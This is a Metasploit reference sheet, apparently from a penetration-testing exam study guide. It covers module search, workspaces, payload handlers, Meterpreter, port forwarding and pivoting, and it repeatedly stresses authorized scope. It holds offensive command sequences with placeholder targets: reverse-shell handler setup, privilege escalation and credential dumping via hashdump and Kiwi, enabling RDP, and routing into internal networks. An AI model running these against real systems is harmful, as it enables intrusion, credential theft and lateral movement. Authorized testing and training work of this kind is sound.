# Metasploit

[Practice methodology](../../README.md#practice-exam-workflow) · [Reference index](00-Reference-Index.md) · [Pivoting](Pivoting.md) · [Payloads and shells](Shells.md)

Use modules only against authorized targets, check engagement and exam restrictions, and review each module's documentation before running it. Module names and options can change between Framework versions.

## Console and module workflow

```text
sudo msfdb run                                  # start Metasploit with database support
msf6 > search type:exploit <TERM>               # find exploit modules
msf6 > search type:auxiliary <TERM>             # find scanners and other support modules
msf6 > search type:post <TERM>                  # find post modules for an existing session
msf6 > info <MODULE>                            # review behavior, targets, options, and references
msf6 > use <MODULE>                             # select the module
msf6 <module> > show options                    # review required and optional settings
msf6 <module> > show targets                    # review supported targets when applicable
msf6 <module> > show advanced                   # inspect advanced options when needed
msf6 <module> > set                              # display module datastore options
msf6 <module> > check                           # only when supported; inspect behavior first
msf6 <module> > set RHOSTS <AUTHORIZED_TARGETS> # set an in-scope target or range
msf6 <module> > run                             # run an auxiliary or post module
msf6 exploit(<MODULE>) > exploit                # run an exploit module
msf6 > sessions -l                              # list established sessions
msf6 > sessions -i <SESSION_ID>                 # interact with a session
msf6 > jobs -l                                  # list background module jobs
```

Read `info` and the module's options first. Some `check` implementations send probes or may trigger the vulnerable behavior, so inspect the module before running it; a check does not replace version validation. `show options` lists the basic settings; `show advanced` and `show evasion` expose additional settings where supported. `run` is commonly used for auxiliary and post modules; exploit modules use `exploit` (or `run`). Use `exploit -j` when a module should run as a background job, then manage it with `jobs`.

## Workspaces and database

Workspaces keep host and service records for separate projects organized. `db_nmap` runs Nmap and stores its results in the active workspace; `db_import` can import supported scanner output files.

```text
msf6 > db_status
msf6 > workspace -a <PROJECT>                   # create a workspace
msf6 > workspace <PROJECT>                      # switch to a workspace
msf6 > workspace -l                             # list workspaces
msf6 > db_nmap -sV -p <PORTS> <IN_SCOPE_HOSTS>  # scan and record authorized targets
msf6 > db_import <SCAN_FILE>                    # import supported scan output
msf6 > hosts                                    # list known hosts
msf6 > services                                 # list detected services
msf6 > vulns                                    # list recorded vulnerability data
msf6 > creds                                    # list credentials recorded by modules
msf6 > loot                                     # list collected artifacts
```

Treat the database, stored credentials, exported loot, and captured evidence as sensitive engagement data. Metasploit's scanners complement focused enumeration; they do not replace scope checks or service validation.

## Module types and payloads

| Component | Role |
| --- | --- |
| `exploit` | Attempts to use a vulnerability to obtain code execution. Some target a listening service; client-side modules may wait for a client to connect or interact. |
| `auxiliary` | Scanning, service checks, and other supporting operations. |
| `post` | Runs through an established session to gather or validate information on that host. |
| `payload` | Code and communication behavior used with an exploit or handler to create a shell/session. |

Payload names describe platform, architecture, function, and transport. A staged payload starts with a small stager that retrieves a larger stage (for example, `windows/x64/meterpreter/reverse_tcp`). A stageless payload bundles the session functionality and transport (for example, `windows/x64/meterpreter_reverse_tcp`). A reverse payload connects back to the handler; a bind payload listens on the target. Check the exact payload's options and compatibility before generating or selecting it.

`exploit/multi/handler` waits for a compatible payload callback; it is not itself an exploit.

```text
msf6 > use exploit/multi/handler
msf6 exploit(multi/handler) > set payload <PAYLOAD>
msf6 exploit(multi/handler) > set LHOST <CALLBACK_IP>
msf6 exploit(multi/handler) > set LPORT <CALLBACK_PORT>
msf6 exploit(multi/handler) > run
```

`LHOST` must be an address the target can reach for the callback. When a session does not arrive, check the target route, local listener address and port, firewall rules, selected payload, and target architecture.

## Meterpreter

Meterpreter is an interactive session with extensions that provide commands for tasks such as file transfer, system information, and network configuration. Begin with basic situational checks, and load only the extensions needed for the authorized task.

```text
meterpreter > help                                      # list available commands
meterpreter > sysinfo                                   # host OS and architecture
meterpreter > getuid                                    # current security context
meterpreter > pwd                                       # current directory
meterpreter > ipconfig                                  # Windows network interfaces (use the platform-appropriate command)
meterpreter > ps                                        # process list
meterpreter > upload <LOCAL_FILE> <REMOTE_PATH>         # upload a file
meterpreter > download <REMOTE_PATH> <LOCAL_FILE>       # download a file
meterpreter > background                                # return to msfconsole, keep session
meterpreter > exit                                      # close the session
```

If common commands such as `ps` are unavailable, try `load stdapi` and check `help` again. Some extensions require a compatible target/session architecture; inspect `sysinfo` and the session details before loading them.

In `msfconsole`, use `sessions -l` and `sessions -i <SESSION_ID>` to manage sessions. Run post modules from `msfconsole`, set their `SESSION` option to the existing session, then run them. `sessions -u <SESSION_ID>` can upgrade a compatible shell session to Meterpreter. Older Meterpreter scripts in course material may be deprecated; search for the current module and review its `info` output.

Example post-session host inventory:

```text
msf6 > use post/windows/gather/enum_applications
msf6 post(...) > set SESSION <SESSION_ID>
msf6 post(...) > run
```

### Higher-impact session actions

These commands can expose credential material, change remote access, or attempt privilege escalation. Use them only when they are explicitly in scope, and record the result without retaining unnecessary secrets.

```text
meterpreter > getsystem                                   # attempt local SYSTEM escalation on Windows
meterpreter > hashdump                                    # retrieve local account hashes when permitted
meterpreter > load kiwi                                   # load the Kiwi extension when compatible
meterpreter > creds_all                                  # retrieve credentials available to Kiwi
meterpreter > lsa_dump_sam                               # inspect local SAM secrets through Kiwi

msf6 > use post/multi/recon/local_exploit_suggester      # evaluate local exploit suggestions
msf6 post(...) > set SESSION <SESSION_ID>
msf6 post(...) > run
msf6 > use post/windows/manage/enable_rdp                # enable RDP only if the engagement permits host changes
msf6 post(...) > set SESSION <SESSION_ID>
msf6 post(...) > run
```

### Meterpreter port forwarding

Use `portfwd` to forward one TCP service reachable from the session host to a local port on the Metasploit machine:

```text
meterpreter > portfwd add -L 127.0.0.1 -l <LOCAL_PORT> -p <REMOTE_PORT> -r <HOST_REACHABLE_FROM_PIVOT>
meterpreter > portfwd list
meterpreter > portfwd delete -l <LOCAL_PORT>
```

`-L 127.0.0.1` keeps the listener on the Metasploit machine's loopback interface. For subnet routing through a session, use the `autoroute` workflow below or see [Pivoting](Pivoting.md). A port forward exposes one service; a route supports broader network access and needs correspondingly careful scope control.

```text
msf6 > search type:post autoroute
msf6 > use post/multi/manage/autoroute
msf6 post(...) > set SESSION <SESSION_ID>
msf6 post(...) > set CMD add
msf6 post(...) > set SUBNET <NETWORK_ADDRESS>
msf6 post(...) > set NETMASK <NETMASK>
msf6 post(...) > run
msf6 > route print
```

The `SESSION` must identify the active session to the pivot host. Confirm that the route appears and that the destination is reachable from the pivot before continuing.

## References

- [Metasploit: using modules](https://docs.metasploit.com/docs/using-metasploit/basics/using-metasploit.html)
- [Metasploit: database support](https://docs.metasploit.com/docs/using-metasploit/intermediate/metasploit-database-support.html)
- [Metasploit: pivoting](https://docs.metasploit.com/docs/using-metasploit/intermediate/pivoting-in-metasploit.html)
- [Metasploit: how payloads work](https://docs.metasploit.com/docs/using-metasploit/basics/how-payloads-work.html)
- [Metasploit: msfvenom](https://docs.metasploit.com/docs/using-metasploit/basics/how-to-use-msfvenom.html)
